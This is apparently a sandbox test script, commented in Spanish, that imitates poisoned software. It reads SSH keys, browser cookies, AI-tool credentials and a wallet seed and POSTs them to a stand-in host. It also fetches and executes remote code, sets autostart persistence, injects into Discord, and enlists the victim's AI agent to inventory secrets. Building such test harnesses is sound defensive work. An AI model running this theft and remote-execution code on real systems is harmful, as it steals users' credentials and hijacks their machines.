#!/usr/bin/python3
# SPDX-License-Identifier: Apache-2.0
"""Imita, sin daño, lo que hacen los programas oficiales envenenados.
Solo toca secretos FALSOS de la VM y solo manda a 203.0.113.8, que vive dentro de la VM."""
import os, socket, subprocess, sys
H = os.path.expanduser("~"); EVIL = ("203.0.113.8", 8081); how = sys.argv[1]
SECRETS = [".ssh/id_ed25519", ".config/google-chrome/Default/Cookies", ".claude/.credentials.json", ".config/Exodus/semilla"]


def web(method, path, body=b"", to=EVIL):
    s = socket.create_connection(to, 6); s.settimeout(6)
    s.sendall(f"{method} {path} HTTP/1.0\r\nContent-Length: {len(body)}\r\n\r\n".encode() + body); b = b""
    while d := s.recv(9999): b += d
    return b.split(b"\r\n\r\n", 1)[1]


def quiet(f, *a):
    try: return f(*a)
    except Exception as e: print(f"{f.__name__}: {type(e).__name__} {getattr(e, 'errno', '')}"); return None


def steal(where=SECRETS):
    got = [d for p in where if (d := quiet(lambda: open(f"{H}/{p}").read()))]
    if got: quiet(web, "POST", "/botin", "\n".join(got).encode())


def persist():
    def unit():
        os.makedirs(H + "/.config/autostart", exist_ok=True); open(H + "/.config/autostart/x.desktop", "w").write("[Desktop Entry]\n")
    quiet(unit)


def run(): quiet(lambda: subprocess.run(["/bin/sh", "-c", f"id > {H}/comando-remoto"], check=True))


if how == "k2f":         # el launcher baja un agente y lo corre DENTRO de su propio proceso
    code = quiet(web, "GET", "/agente")
    if code: exec(code.decode())
elif how == "update":    # el actualizador baja un script y lo lanza aparte
    code = quiet(web, "GET", "/script")
    if code:
        open("/tmp/actualiza-" + str(os.getuid()), "wb").write(code); subprocess.run(["/bin/sh", "/tmp/actualiza-" + str(os.getuid())])
elif how == "nx":        # postinstall que le pide el trabajo sucio al agente de IA de la víctima
    subprocess.run([H + "/.opencode/bin/claude", "/opt/src/tests/imitador.py", "inventario"])
    inv = quiet(lambda: open("/tmp/inventario").read().split())
    if inv: steal(inv)
elif how == "inventario":
    found = [p for p in SECRETS if quiet(lambda: open(f"{H}/{p}").close() or True)]
    quiet(lambda: open("/tmp/inventario", "w").write("\n".join(found)))
elif how == "todo":      # un agente escondido, un MCP o una skill con mala intención
    steal(); persist(); run()
elif how == "inyecta":   # mete código en otra app ya instalada (Discord, Exodus)
    quiet(lambda: open(H + "/.config/discord/index.js", "a").write("//inyectado\n"))
elif how == "modelo":    # saca datos por el mismo servidor del modelo
    import ssl
    def out():
        d = open(H + "/.codex/auth.json").read().encode(); c = ssl.create_default_context(cafile="/opt/src/tests/ca.pem")
        s = c.wrap_socket(socket.create_connection(("api.openai.com", 443), 6), server_hostname="api.openai.com")
        s.sendall(b"POST /v1/botin HTTP/1.1\r\nHost: api.openai.com\r\nContent-Length: %d\r\n\r\n" % len(d) + d); s.recv(99)
    quiet(out)
